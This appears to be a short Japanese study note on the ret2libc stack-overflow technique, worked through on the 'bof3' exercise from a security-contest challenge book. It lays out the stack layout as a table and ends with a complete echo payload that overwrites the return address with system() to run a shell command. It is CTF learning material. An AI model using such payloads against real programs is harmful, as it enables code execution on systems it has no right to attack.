## pwn手法. ##
## ret2libc ###

セキュリティコンテストチャレンジブックのbof3を使った  
buffer変数の領域を超えてスタックを破壊し、関数のリターンアドレスにコマンドを実行させる。


```
buffer
```
```
<buffer変数のスタック領域>
<関数のリターンアドレス> => $eip
```
この状態からbuffer変数を溢れさせる
↓

アドレス|入力値|改ざん後
:-:|:-|:-
buffer変数のスタック|AAAA|何かしらの処理aアドレスでsystem関数に呼ばれるbuffer変数
関数のリターンアドレス|0xb7e19200 (system)|system関数が呼ばれる
何かしらの処理a|BBBB(ダミー)|system関数のリターンアドレス
何かしらの処理b|0x0804a060(buffer変数のアドレス)|system関数の引数として渡される

↓
``` bash
$echo -e '/bin/sh -c ls #AAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x00\x92\xe1\xb7BBBB\x60\xa0\x04\x08'|./bof3
```
